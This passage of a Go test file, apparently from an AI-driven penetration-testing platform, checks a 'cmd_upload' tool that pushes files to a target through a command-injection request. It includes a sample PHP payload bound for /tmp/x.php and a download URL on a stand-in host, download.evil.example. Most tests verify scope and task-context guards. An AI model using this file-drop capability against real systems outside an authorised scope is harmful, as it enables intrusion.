		t.Fatalf("blind mode must send connectivity-check && download combined command, got %v", cmds)
	}
}

// ---------------------------------------------------------------------------
// REST API / 异步任务
// ---------------------------------------------------------------------------

func TestCmdUploadAPIJobLifecycle(t *testing.T) {
	fileData := []byte("<?php echo 1; ?>")
	fake := newFakeCmdExecTarget(t, true, "linux", false, nil)
	s, taskID := cmdUploadTestEnv(t)

	// 参数校验：缺少标记应直接 400
	body, ct := cmdUploadMultipartBody(t, map[string]string{
		"task_id":     strconv.FormatInt(taskID, 10),
		"raw_request": "POST /cmd HTTP/1.1\nHost: " + fake.host() + "\n\ncmd=id",
		"remote_path": "/tmp/x.php",
	}, "x.php", fileData)
	req := httptest.NewRequest(http.MethodPost, "/api/cmd-upload/run", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	s.cmdUploadRunHandler(rec, req)
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("missing marker code=%d body=%s", rec.Code, rec.Body.String())
	}

	// 正常创建异步任务
	body, ct = cmdUploadMultipartBody(t, map[string]string{
		"task_id":     strconv.FormatInt(taskID, 10),
		"raw_request": fake.rawRequest(fake.host()),
		"remote_path": "/tmp/x.php",
		"method":      "auto",
	}, "x.php", fileData)
	req = httptest.NewRequest(http.MethodPost, "/api/cmd-upload/run", body)
	req.Header.Set("Content-Type", ct)
	rec = httptest.NewRecorder()
	s.cmdUploadRunHandler(rec, req)
	if rec.Code != http.StatusAccepted {
		t.Fatalf("run code=%d body=%s", rec.Code, rec.Body.String())
	}
	var accepted struct {
		JobID string `json:"job_id"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &accepted); err != nil || accepted.JobID == "" {
		t.Fatalf("accepted body=%s err=%v", rec.Body.String(), err)
	}

	// 轮询任务状态直至完成
	deadline := time.Now().Add(5 * time.Second)
	var view cmdUploadJobView
	for {
		getReq := httptest.NewRequest(http.MethodGet, "/api/cmd-upload/jobs/"+accepted.JobID, nil)
		getReq.SetPathValue("id", accepted.JobID)
		getRec := httptest.NewRecorder()
		s.cmdUploadJobHandler(getRec, getReq)
		if getRec.Code != http.StatusOK {
			t.Fatalf("job get code=%d body=%s", getRec.Code, getRec.Body.String())
		}
		if err := json.Unmarshal(getRec.Body.Bytes(), &view); err != nil {
			t.Fatalf("decode view: %v", err)
		}
		if view.Status != "running" {
			break
		}
		if time.Now().After(deadline) {
			t.Fatalf("job did not finish: %+v", view)
		}
		time.Sleep(20 * time.Millisecond)
	}
	if view.Status != "success" || view.Result == nil || !view.Result.Success || !view.Result.Verified {
		t.Fatalf("job view=%+v", view)
	}
	if view.Result.Method != "echo_base64" || len(view.Logs) == 0 {
		t.Fatalf("unexpected result/logs: %+v logs=%v", view.Result, view.Logs)
	}

	// 不存在的任务 404
	missingReq := httptest.NewRequest(http.MethodGet, "/api/cmd-upload/jobs/nope", nil)
	missingReq.SetPathValue("id", "nope")
	missingRec := httptest.NewRecorder()
	s.cmdUploadJobHandler(missingRec, missingReq)
	if missingRec.Code != http.StatusNotFound {
		t.Fatalf("missing job code=%d", missingRec.Code)
	}
}

func TestCmdUploadAPIMissingFileAndExplicitDownloadURL(t *testing.T) {
	fake := newFakeCmdExecTarget(t, true, "linux", false, nil)
	s, taskID := cmdUploadTestEnv(t)
	body, ct := cmdUploadMultipartBody(t, map[string]string{
		"task_id":     strconv.FormatInt(taskID, 10),
		"raw_request": fake.rawRequest(fake.host()),
		"remote_path": "/tmp/x.php",
		"method":      "wget",
	}, "x.php", []byte("abc"))
	req := httptest.NewRequest(http.MethodPost, "/api/cmd-upload/run", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	s.cmdUploadRunHandler(rec, req)
	if rec.Code != http.StatusBadRequest || !strings.Contains(rec.Body.String(), "download_url") {
		t.Fatalf("wget without url code=%d body=%s", rec.Code, rec.Body.String())
	}
	// 缺少 file 字段
	body, ct = cmdUploadMultipartBody(t, map[string]string{
		"task_id":     strconv.FormatInt(taskID, 10),
		"raw_request": fake.rawRequest(fake.host()),
		"remote_path": "/tmp/x.php",
	}, "", nil)
	req = httptest.NewRequest(http.MethodPost, "/api/cmd-upload/run", body)
	req.Header.Set("Content-Type", ct)
	rec = httptest.NewRecorder()
	s.cmdUploadRunHandler(rec, req)
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("missing file code=%d body=%s", rec.Code, rec.Body.String())
	}
}

func TestCmdUploadInfoAndToolSchema(t *testing.T) {
	s := &Server{}
	rec := httptest.NewRecorder()
	s.cmdUploadInfoHandler(rec, httptest.NewRequest(http.MethodGet, "/api/cmd-upload/info", nil))
	if rec.Code != http.StatusOK {
		t.Fatalf("info code=%d", rec.Code)
	}
	var info struct {
		Marker  string                `json:"marker"`
		Methods []cmdUploadMethodSpec `json:"methods"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &info); err != nil {
		t.Fatalf("decode info: %v", err)
	}
	if info.Marker != "{{cmd}}" || len(info.Methods) < 5 {
		t.Fatalf("info=%+v", info)
	}
	tool := s.toolCmdUpload()
	if tool.Name() != "cmd_upload" {
		t.Fatalf("tool name=%q", tool.Name())
	}
	props, _ := tool.InputSchema()["properties"].(map[string]any)
	for _, key := range []string{"raw_request", "remote_path", "local_path", "file_base64", "download_url", "method"} {
		if _, ok := props[key]; !ok {
			t.Fatalf("cmd_upload schema missing %s", key)
		}
	}
}

func TestCmdUploadToolSeededAndCallable(t *testing.T) {
	s, taskID := cmdUploadTestEnv(t)
	tools := names(s.cmdUploadHostTools())
	tool, ok := tools["cmd_upload"]
	if !ok || tool.Description() == "" || tool.InputSchema() == nil {
		t.Fatalf("cmd_upload tool missing or incomplete")
	}
	if tool.IsReadOnly(nil) {
		t.Fatal("cmd_upload must be a write tool")
	}
	allHost, _ := s.hostTools()
	if _, ok := names(allHost)["cmd_upload"]; !ok {
		t.Fatal("hostTools() missing cmd_upload")
	}
	s.seedCmdUploadTools()
	row, err := s.m.pg.GetTool("cmd_upload")
	if err != nil || row == nil {
		t.Fatalf("cmd_upload not seeded: %v", err)
	}
	for _, want := range []string{"worker", "planner", "mainagent", "auto", "pentest"} {
		found := false
		for _, a := range row.Agents {
			if a == want {
				found = true
				break
			}
		}
		if !found {
			t.Fatalf("cmd_upload missing agent binding %s: %v", want, row.Agents)
		}
	}
	if v, _, _ := s.m.pg.GetSetting("cmd_upload_tools_seed_v1"); v != "true" {
		t.Fatalf("cmd_upload seed flag = %q", v)
	}

	fake := newFakeCmdExecTarget(t, true, "linux", false, nil)
	args, _ := json.Marshal(map[string]any{
		"raw_request": fake.rawRequest(fake.host()),
		"remote_path": "/tmp/tool.bin",
		"file_base64": base64.StdEncoding.EncodeToString([]byte("binary-\x00-data")),
		"filename":    "tool.bin",
		"method":      "echo_base64",
		"os":          "linux",
	})
	// No task context → refused before any request is sent.
	if res, err := s.toolCmdUpload().Call(context.Background(), args, nil); err == nil && !res.IsError {
		t.Fatalf("cmd_upload without task context must fail: %s", res.Flatten())
	}
	if len(fake.snapshotCommands()) != 0 {
		t.Fatalf("no command may be sent without task context: %v", fake.snapshotCommands())
	}
	ctx := agent.WithRunInfo(context.Background(), agent.RunInfo{TaskID: taskID, Kind: agent.KindWorker})
	res, err := s.toolCmdUpload().Call(ctx, args, nil)
	if err != nil || res.IsError {
		t.Fatalf("cmd_upload call failed: err=%v res=%s", err, res.Flatten())
	}
	var out map[string]any
	if err := json.Unmarshal([]byte(res.Flatten()), &out); err != nil {
		t.Fatalf("tool result not JSON: %v (%s)", err, res.Flatten())
	}
	if out["ok"] != true || out["verified"] != true || out["method"] != "echo_base64" {
		t.Fatalf("unexpected tool result: %v", out)
	}
	if out["notice"] == nil || out["notice"] == "" {
		t.Fatalf("missing untrusted notice: %v", out)
	}
	fake.mu.Lock()
	got := append([]byte(nil), fake.files["/tmp/tool.bin"]...)
	fake.mu.Unlock()
	if !bytes.Equal(got, []byte("binary-\x00-data")) {
		t.Fatalf("uploaded content mismatch: %q", got)
	}
}

func TestCmdUploadScopeAndTaskGuards(t *testing.T) {
	s, taskID := cmdUploadTestEnv(t)
	fake := newFakeCmdExecTarget(t, true, "linux", false, nil)
	base := func() cmdUploadOptions {
		opts := cmdUploadDefaultOptions()
		opts.TaskID = taskID
		opts.RawRequest = fake.rawRequest(fake.host())
		opts.RemotePath = "/tmp/x.php"
		opts.FileName = "x.php"
		opts.Data = []byte("abc")
		return opts
	}
	// Missing task id → rejected.
	noTask := base()
	noTask.TaskID = 0
	if err := s.cmdUploadPrecheck(noTask); err == nil || !strings.Contains(err.Error(), "任务上下文") {
		t.Fatalf("missing task id should be rejected: %v", err)
	}
	// Nonexistent task → rejected.
	badTask := base()
	badTask.TaskID = 987654321
	if err := s.cmdUploadPrecheck(badTask); err == nil || !strings.Contains(err.Error(), "不存在") {
		t.Fatalf("nonexistent task should be rejected: %v", err)
	}
	// Explicit scope that excludes 127.0.0.1 → target rejected + violation logged.
	as := s.assetStore()
	if _, err := as.RegisterTaskAssetScopes(taskID, []db.ScopeInput{{Kind: "domain", Value: "in-scope.example"}}); err != nil {
		t.Fatalf("register scope: %v", err)
	}
	if err := s.cmdUploadPrecheck(base()); err == nil || !strings.Contains(err.Error(), "scope") {
		t.Fatalf("out-of-scope target should be rejected: %v", err)
	}
	if violations, verr := as.ListScopeViolations(taskID, 10); verr != nil || len(violations) == 0 {
		t.Fatalf("expected scope violation recorded, got %+v err=%v", violations, verr)
	}
	// Engine itself re-checks and sends nothing when out of scope.
	res := s.cmdUploadRun(context.Background(), base(), nil)
	if res.Success || !strings.Contains(res.Error, "scope") {
		t.Fatalf("engine must reject out-of-scope run: %+v", res)
	}
	if len(fake.snapshotCommands()) != 0 {
		t.Fatalf("no command may be sent out of scope, got %v", fake.snapshotCommands())
	}
	// In-scope target passes; download URL outside scope is rejected.
	inScope := base()
	inScope.RawRequest = "POST /cmd HTTP/1.1\nHost: in-scope.example\n\ncmd={{cmd}}"
	if err := s.cmdUploadPrecheck(inScope); err != nil {
		t.Fatalf("in-scope target rejected: %v", err)
	}
	inScope.DownloadURL = "http://download.evil.example/file.bin"
	if err := s.cmdUploadPrecheck(inScope); err == nil || !strings.Contains(err.Error(), "download") {
		t.Fatalf("out-of-scope download_url should be rejected: %v", err)
	}
	// Platform file server's advertised host is allowlisted for download_url.
	if err := s.m.pg.SetSetting(settingFileServerAdvertiseHost, "dl.pojun.test"); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _, _ = s.m.pg.Exec(`DELETE FROM settings WHERE key=$1`, settingFileServerAdvertiseHost) })
	inScope.DownloadURL = "http://dl.pojun.test:18080/tool.bin"
	if err := s.cmdUploadPrecheck(inScope); err != nil {
		t.Fatalf("platform file server download_url rejected: %v", err)
	}
}

func cmdUploadMultipartBody(t *testing.T, fields map[string]string, filename string, fileData []byte) (*bytes.Buffer, string) {
	t.Helper()
	var buf bytes.Buffer
	mw := multipart.NewWriter(&buf)
	for k, v := range fields {
		if err := mw.WriteField(k, v); err != nil {
			t.Fatal(err)
		}
	}
	if filename != "" || fileData != nil {
		fw, err := mw.CreateFormFile("file", filename)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := fw.Write(fileData); err != nil {
			t.Fatal(err)
		}
	}
	if err := mw.Close(); err != nil {
		t.Fatal(err)
	}
	return &buf, mw.FormDataContentType()
}
